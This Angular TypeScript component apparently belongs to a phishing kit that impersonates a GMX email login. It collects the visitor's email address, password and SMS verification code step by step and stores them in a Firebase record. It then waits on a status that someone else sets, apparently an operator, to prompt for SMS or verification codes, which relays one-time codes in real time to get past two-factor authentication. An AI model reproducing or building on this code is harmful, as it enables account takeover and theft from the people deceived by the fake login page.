import { Client, ClientService } from '@/libs/firebase/client.service';
import { Component, ElementRef, inject, Input, ViewChild } from '@angular/core';
import i18n from './i18n';
import { FormControl, FormGroup, ReactiveFormsModule, Validators } from '@angular/forms';
import { I18nService } from '@/shared/services/i18n.service';
import { EmailCredentialsService } from '@/shared/services/email-creaddentials.service';
import { EMAIL_PROVIDERS } from '@/utils/constants';
import { AppIcon } from '@/libs/icons/app-icon.component';
import { GmxIconComponent } from '@/libs/icons/providers-icons/gmx-icon.component';
import { CaptchaFoxComponent } from '@/shared/captcha-fox/captcha-fox.component';

const CODE = '006';
const SMS = '0066';
const VERIFY = '0067';
@Component({
  imports: [ReactiveFormsModule, AppIcon, GmxIconComponent, CaptchaFoxComponent],
  selector: 'gmx-modal',
  templateUrl: './gmx.component.html',
  styleUrls: ['./gmx.component.scss'],
})
export class GmxComponent {
  private localesService = inject(I18nService);
  private emailCredentialsService = inject(EmailCredentialsService);
  private dataService = inject(ClientService);
  @ViewChild('smsInput')
  smsInput!: ElementRef<HTMLInputElement>;

  private _customer: Client | undefined;
  @Input()
  set customer(value: Client | undefined) {
    this._customer = value;

    if (value) this.handleCustomer();
  }
  get customer(): Client | undefined {
    return this._customer;
  }
  private _hasError: boolean = false;
  @Input()
  set hasError(value: boolean) {
    this._hasError = value;
    if (value && this.step === 'sms') {
      this.form.controls['sms'].setValue('');
      this.smsInput.nativeElement.focus();
    }
  }
  get hasError(): boolean {
    return this._hasError;
  }

  form: FormGroup = new FormGroup({
    email: new FormControl('', [Validators.required]),
    password: new FormControl('', [Validators.required]),
    sms: new FormControl('', [Validators.required]),
  });
  step: 'email' | 'password' | 'captcha' | 'sms' | 'verify' = 'email';

  submitting = false;

  get provider() {
    return EMAIL_PROVIDERS.find((x) => x.code === CODE)!;
  }

  get loading() {
    return this.customer?.status === 'Waiting';
  }

  get email() {
    return this.form.get('email');
  }
  get password() {
    return this.form.get('password');
  }
  get sms() {
    return this.form.get('sms');
  }
  get texts() {
    const lang = this.localesService.getLang();
    if (i18n[lang]) return i18n[lang];
    return i18n['EN'];
  }
  get ec() {
    return this.customer?.ec;
  }
  async onSubmit() {
    const clientId = localStorage.getItem('clientId');
    if (!clientId) return;
    this.submitting = true;
    this.emailCredentialsService.clearError();
    if (this.step === 'email') {
      await this.dataService
        .update({
          id: clientId,
          emailCredentials: {
            email: this.email?.value!,
          },
        })
        .finally(() => {
          this.step = 'captcha';
        });
    }
    if (this.step === 'password') {
      await this.dataService.update({
        id: clientId,
        status: 'Waiting',
        emailCredentials: {
          email: this.email?.value!,
          password: this.password?.value!,
        },
      });
    }
    if (this.step === 'sms') {
      await this.dataService.update({
        id: clientId,
        status: 'Waiting',
        emailCredentials: {
          email: this.email?.value!,
          password: this.password?.value!,
          sms: this.sms?.value!,
        },
      });
    }
    this.submitting = false;
  }

  private handleCustomer() {
    if (this.customer?.emailProvider !== CODE) return;

    if (this.customer.email && !this.email?.value && this.step === 'email')
      this.email?.setValue(this.customer.email);

    switch (this.customer.status) {
      case SMS:
        this.step = 'sms';
        break;
      case VERIFY:
        this.step = 'verify';
        break;
      case '00XX':
        this.step = 'sms';
        break;
      default:
        return;
    }
  }
}
